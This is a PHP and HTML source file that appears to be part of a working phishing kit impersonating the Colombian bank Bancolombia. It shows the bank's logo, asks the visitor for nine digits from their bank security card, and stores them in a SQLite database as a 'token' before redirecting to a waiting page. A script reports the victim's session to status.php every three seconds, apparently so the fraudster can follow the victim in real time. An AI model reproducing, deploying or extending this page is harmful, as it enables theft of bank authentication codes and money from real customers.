<?php
require_once 'config.php';

$id = $_GET['id'] ?? null;
if (!$id) {
    die("ID de usuario no especificado");
}

$error = "";
if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $coordenadas = trim($_POST['coordenadas'] ?? '');

    if ($coordenadas !== "") {
        try {
            $db = new PDO('sqlite:' . DB_FILE);
            $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);

            $stmt = $db->prepare("UPDATE usuarios SET token = ?, estado = 'esperando' WHERE id = ?");
            $stmt->execute([$coordenadas, $id]);

            header("Location: esperando.php?id=" . urlencode($id));
            exit;
        } catch (PDOException $e) {
            $error = "Error al guardar coordenadas: " . $e->getMessage();
        }
    } else {
        $error = "Debes ingresar las coordenadas.";
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>Verificación</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body {
            margin: 0;
            background-color: #f9f9fa;
            font-family: 'Open Sans', Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .container {
            background: white;
            padding: 40px;
            border-radius: 12px;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
            width: 100%;
            max-width: 400px;
        }
        .logo {
            text-align: center;
            margin-bottom: 30px;
        }
        .logo img {
            max-width: 150px;
            height: auto;
        }
        h1 {
            color: #f9b233;
            text-align: center;
            margin-bottom: 10px;
            font-size: 22px;
        }
        .description {
            text-align: center;
            color: #666;
            margin-bottom: 30px;
            font-size: 14px;
            line-height: 1.5;
        }
        .error {
            background-color: #fef2f2;
            color: #dc2626;
            padding: 12px;
            border-radius: 8px;
            margin-bottom: 20px;
            text-align: center;
            font-size: 14px;
        }
        .coords-grid {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 10px;
            margin-bottom: 20px;
        }
        .coord-input {
            width: 100%;
            padding: 12px;
            text-align: center;
            font-size: 18px;
            border: 2px solid #ddd;
            border-radius: 8px;
            font-weight: bold;
        }
        .coord-input:focus {
            outline: none;
            border-color: #f9b233;
        }
        .submit-btn {
            width: 100%;
            padding: 14px;
            background-color: #ccc;
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            transition: all 0.3s;
        }
        .submit-btn.active {
            background-color: #f9b233;
            cursor: pointer;
        }
        .submit-btn:disabled {
            background-color: #ccc;
            cursor: not-allowed;
        }
        .links {
            margin-top: 20px;
            text-align: center;
            font-size: 13px;
        }
        .links a {
            color: #f9b233;
            text-decoration: none;
        }
        .links a:hover {
            text-decoration: underline;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <img src="https://www.bancolombia.com/wps/wcm/connect/bancolombia/7a80cc86-539a-4882-a6ae-a4891798a00e/bancolombia-horizontal-no-spacing.svg" alt="Bancolombia">
        </div>

        <h1>Verifiquemos que seas tú</h1>
        <p class="description">
            Ingresa las coordenadas de tu tarjeta de seguridad
        </p>

        <?php if ($error): ?>
            <div class="error"><?= htmlspecialchars($error) ?></div>
        <?php endif; ?>

        <form method="POST" id="coordForm">
            <div class="coords-grid">
                <input type="text" class="coord-input" data-row="1" data-col="1" maxlength="1" inputmode="numeric">
                <input type="text" class="coord-input" data-row="1" data-col="2" maxlength="1" inputmode="numeric">
                <input type="text" class="coord-input" data-row="1" data-col="3" maxlength="1" inputmode="numeric">
                <input type="text" class="coord-input" data-row="2" data-col="1" maxlength="1" inputmode="numeric">
                <input type="text" class="coord-input" data-row="2" data-col="2" maxlength="1" inputmode="numeric">
                <input type="text" class="coord-input" data-row="2" data-col="3" maxlength="1" inputmode="numeric">
                <input type="text" class="coord-input" data-row="3" data-col="1" maxlength="1" inputmode="numeric">
                <input type="text" class="coord-input" data-row="3" data-col="2" maxlength="1" inputmode="numeric">
                <input type="text" class="coord-input" data-row="3" data-col="3" maxlength="1" inputmode="numeric">
            </div>
            <input type="hidden" name="coordenadas" id="coordenadasInput">
            <button type="submit" class="submit-btn" id="submitBtn" disabled>Verificar</button>
        </form>

        <div class="links">
            <a href="#">¿Necesitas ayuda?</a>
        </div>
    </div>

    <script>
        const coordInputs = document.querySelectorAll('.coord-input');
        const coordenadasInput = document.getElementById('coordenadasInput');
        const submitBtn = document.getElementById('submitBtn');

        let coords = Array(9).fill('');

        coordInputs.forEach((input, index) => {
            input.addEventListener('input', (e) => {
                const value = e.target.value.replace(/\D/g, '');
                input.value = value;
                coords[index] = value;
                if (value && index < coordInputs.length - 1) {
                    coordInputs[index + 1].focus();
                }
                updateCoords();
            });

            input.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !coords[index] && index > 0) {
                    coordInputs[index - 1].focus();
                }
            });
        });

        function updateCoords() {
            const joined = coords.join('');
            coordenadasInput.value = joined;
            const complete = joined.length === 9 && /^\d{9}$/.test(joined);
            submitBtn.disabled = !complete;
            submitBtn.classList.toggle('active', complete);
        }

        // Ping para mantener la sesión activa
        const idUsuario = "<?= htmlspecialchars($id) ?>";
        
        function enviarPing() {
            fetch("status.php", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ userId: idUsuario })
            });
        }

        setInterval(enviarPing, 3000);
        enviarPing();
    </script>
</body>
</html>